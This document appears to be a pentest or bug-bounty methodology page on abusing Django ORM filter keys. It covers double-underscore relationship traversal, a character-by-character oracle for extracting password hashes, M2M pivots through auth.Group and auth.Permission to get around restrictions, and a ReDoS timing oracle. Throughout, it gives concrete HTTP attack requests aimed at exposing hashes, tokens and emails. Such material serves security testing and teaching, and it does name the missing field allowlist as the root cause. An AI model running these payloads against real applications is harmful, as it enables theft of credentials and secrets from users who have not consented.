# Django ORM Relational Filtering Attacks

## Overview

Django apps passing unvalidated user input as filter **keys** (not values) into `filter()`/`exclude()` → attackers abuse Django's `__` traversal to read related models. Chaining relationships + field lookups as boolean oracles → extract sensitive fields char-by-char. Affects any Django/DRF app exposing user-controlled filter params without strict allowlisting.

## Indicators of Vulnerability

- Endpoints accept filter/search params where **field name** is user-controlled (e.g., `?search_field=...&search_value=...`)
- Uses DRF `DjangoFilterBackend` or similar generic filter backends
- Errors leak Django internals: `django.db.models.query.QuerySet`, field resolution errors
- Double-underscore syntax in filter params doesn't error (`?field=author__id` returns valid results)
- API differentiates "match found" vs "no match" in body/status

## Exploitation

### 1. Identify User-Controlled Filter Keys

```
GET /api/v1/articles/?search_field=author__id&search_value=1
# If results differ from invalid field → potentially vulnerable
```

### 2. Basic Relational Filtering

```
GET /api/v1/articles/?search_field=author__password__startswith&search_value=pbkdf2_sha256
# ORM: Article.objects.filter(author__password__startswith='pbkdf2_sha256')
# Results → prefix matches; extend one char and repeat

GET /api/v1/articles/?search_field=author__password__startswith&search_value=pbkdf2_sha256$
GET /api/v1/articles/?search_field=author__password__startswith&search_value=pbkdf2_sha256$1
# Continue until full hash extracted
```

### 3. Exploit Many-to-Many Relationships

```
GET /api/v1/items/?field=category__items__owner__groups__user__password__startswith&value=pbkdf2
# Reaches auth.User from unrelated model via 5 relationships
```

### 4. Bypass Filter Restrictions via M2M Pivots

```
# Direct path (may be blocked):
#   author__password
#
# Pivot through Group (auth.Group has 'user' reverse FK to auth.User):
#   author__groups__user__password
#
# Pivot through Permission (auth.Permission has 'user' reverse M2M):
#   author__user_permissions__user__password
```

### 5. ReDoS Timing Oracle (When No Boolean Feedback)

```
GET /api/v1/articles/?author__email__regex=^a]((((((((((((.*)*)*)*)*)*)*)*)*)*)*)*)*$
# Slow/timeout → email starts with 'a' (catastrophic backtracking)
# Fast → no match
```

## Example Requests

```http
# Match:
GET /api/v1/articles/?search_field=author__password__startswith&search_value=pbkdf2_sha256 HTTP/1.1
Host: target.example.com
# 200 OK with articles → prefix matches

# No match:
GET /api/v1/articles/?search_field=author__password__startswith&search_value=bcrypt HTTP/1.1
# 200 OK empty → no match

# M2M pivot:
GET /api/v1/items/?field=category__items__owner__groups__user__password__startswith&value=pbkdf2 HTTP/1.1
```

## Validation

**CONFIRM:** `?search_field=author__username__startswith&search_value=a` — response differs by match.

**EXPLOIT:** char-by-char via `__startswith` until full hash recovered.

**POC:**
- Full hash extraction → offline cracking
- Email/username enum via `__startswith`/`__contains`
- Token extraction (API keys, reset tokens) from related models
- Roles/permissions via `auth.Group`/`auth.Permission` traversal

## Key Takeaways

- **Root cause**: user input used as filter **key** (field name), not value; no allowlist of permitted fields
- Django/DRF with `DjangoFilterBackend`, custom filter logic with `**kwargs` from query params
- P3–P4 for non-sensitive enum; P1 if hashes/tokens/secrets extractable
- Same pattern: SQLAlchemy, Active Record/Ransack, Sequelize, Strapi (CVE-2023-22894)
- Beyond `__startswith`: `__in`, `__range`, `__isnull`, `__contains`, `__regex` all useful depending on response differentiation
